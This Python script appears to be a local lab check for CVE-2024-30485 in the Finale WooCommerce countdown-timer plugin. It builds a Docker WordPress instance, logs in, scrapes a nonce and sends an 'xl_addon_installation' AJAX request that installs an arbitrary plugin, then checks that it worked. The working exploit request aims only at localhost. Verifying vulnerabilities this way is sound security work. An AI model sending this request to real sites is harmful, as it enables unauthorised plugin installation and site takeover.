#!/usr/bin/env python3
"""CVE-2024-30485 — verifikasi dengan WooCommerce aktif (prasyarat halaman xl-payments)."""
import os, re, sys, json, time, shutil, urllib.request, urllib.parse, http.cookiejar, subprocess
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import ACTIVE, SUDO_ENV

CVE, SLUG = "CVE-2024-30485", "finale-woocommerce-sales-countdown-timer-discount"
PORT = 8095; base = f"http://127.0.0.1:{PORT}"

COMPOSE = '''services:
  db:
    image: mariadb:11
    environment: {MARIADB_ROOT_PASSWORD: rootpw, MARIADB_DATABASE: wordpress}
    volumes: [db:/var/lib/mysql]
  wp:
    image: wordpress:6.7-php8.2-apache
    depends_on: [db]
    ports: ["%PORT%:80"]
    environment:
      WORDPRESS_CONFIG_EXTRA: |
        ini_set('display_errors', 0);
        define('WP_DEBUG_DISPLAY', false);
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: root
      WORDPRESS_DB_PASSWORD: rootpw
      WORDPRESS_DB_NAME: wordpress
    volumes:
      - ./plugin:/var/www/html/wp-content/plugins/%SLUG%
      - ./woocommerce:/var/www/html/wp-content/plugins/woocommerce
  cli:
    image: wordpress:cli-php8.2
    depends_on: [wp]
    user: "33:33"
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: root, WORDPRESS_DB_PASSWORD: rootpw, WORDPRESS_DB_NAME: wordpress}
    volumes:
      - ./plugin:/var/www/html/wp-content/plugins/%SLUG%
      - ./woocommerce:/var/www/html/wp-content/plugins/woocommerce
    entrypoint: ["sleep","infinity"]
volumes:
  db: {}
'''

def sudo(*a, cwd=ACTIVE, timeout=180):
    try: return subprocess.run(["sudo","-A",*a],env=SUDO_ENV,cwd=cwd,capture_output=True,text=True,timeout=timeout)
    except subprocess.TimeoutExpired: return None

shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{CVE}"
subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
shutil.copytree(subs[0], os.path.join(ACTIVE, "plugin"))
shutil.copytree("/home/fayrieren/0xfay-lab-verified/work/labs/deps/woocommerce/woocommerce", os.path.join(ACTIVE, "woocommerce"))
open(os.path.join(ACTIVE, "docker-compose.yml"), "w").write(COMPOSE.replace("%PORT%", str(PORT)).replace("%SLUG%", SLUG))
r = sudo("docker", "compose", "up", "-d", timeout=300)
print("up:", r.returncode if r else "timeout")
time.sleep(18)

# seed: install WP + activate WC + finale
php = """<?php
$_SERVER['HTTP_HOST']='127.0.0.1:8095';
define('WP_INSTALLING', true);
require '/var/www/html/wp-load.php';
require_once ABSPATH.'wp-admin/includes/upgrade.php';
require_once ABSPATH.'wp-admin/includes/plugin.php';
if ((int)$GLOBALS['wpdb']->get_var("SELECT COUNT(*) FROM wp_users")==0) {
    wp_install('Lab','admin','admin@lab.local',true,'','adminpass');
}
foreach (['woocommerce/woocommerce.php','%SLUG%/finale-woocommerce-sales-countdown-timer-discount-plugin-lite.php'] as $p) {
    $r = activate_plugin($p);
    echo "ACT $p: ".(is_wp_error($r)?$r->get_error_message():'OK')."\\n";
}
echo "WC_ACTIVE=".(is_plugin_active('woocommerce/woocommerce.php')?'1':'0')."\\n";
""".replace("%SLUG%", SLUG)
r = subprocess.run(["sudo","-A","docker","compose","exec","-T","-u","root","wp","sh","-c",
                    "cat > /var/www/html/s.php && cd /var/www/html && php s.php 2>&1"],
                   env=SUDO_ENV, cwd=ACTIVE, input=php, capture_output=True, text=True, timeout=180)
print("seed:", r.stdout[-400:])

# login + fetch xl-payments page
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj)); op.addheaders=[("User-Agent","Mozilla/5.0")]
op.open(base + "/wp-login.php", data=urllib.parse.urlencode({"log":"admin","pwd":"adminpass","wp-submit":"Log In","redirect_to":f"{base}/wp-admin/","testcookie":"1"}).encode())
page = op.open(base + "/wp-admin/admin.php?page=xl-payments").read().decode("utf-8","replace")
print("xl-payments len:", len(page))
m = re.search(r'"nonce"\s*:\s*"([a-f0-9]+)"', page)
print("nonce:", m.group(1) if m else "NONE")

if m:
    nonce = m.group(1)
    req = urllib.request.Request(base + "/wp-admin/admin-ajax.php",
        data=urllib.parse.urlencode({"action":"xl_addon_installation","xl_slug":"hello-dolly","xl_file":"/hello.php","nonce":nonce}).encode(), method="POST")
    req.add_header("Cookie", "; ".join(f"{c.name}={c.value}" for c in cj))
    req.add_header("Referer", base + "/wp-admin/"); req.add_header("Origin", base)
    try:
        r = op.open(req, timeout=180); print("AJAX:", r.status, r.read().decode("utf-8","replace")[:250])
    except urllib.error.HTTPError as e: print("AJAX HTTP", e.code, e.read()[:200])
    # objective check
    php2 = """<?php $_SERVER['HTTP_HOST']='127.0.0.1:8095'; require '/var/www/html/wp-load.php';
    echo "ACTIVE=".json_encode(get_option('active_plugins'))." EXISTS=".(file_exists(WP_PLUGIN_DIR.'/hello-dolly/hello.php')?'1':'0');"""
    rr = subprocess.run(["sudo","-A","docker","compose","exec","-T","-u","root","wp","sh","-c","cat > /var/www/html/v.php && cd /var/www/html && php v.php"],
        env=SUDO_ENV, cwd=ACTIVE, input=php2, capture_output=True, text=True, timeout=90)
    print("PROOF:", rr.stdout[:400])
sudo("docker", "compose", "down", "-v", timeout=90)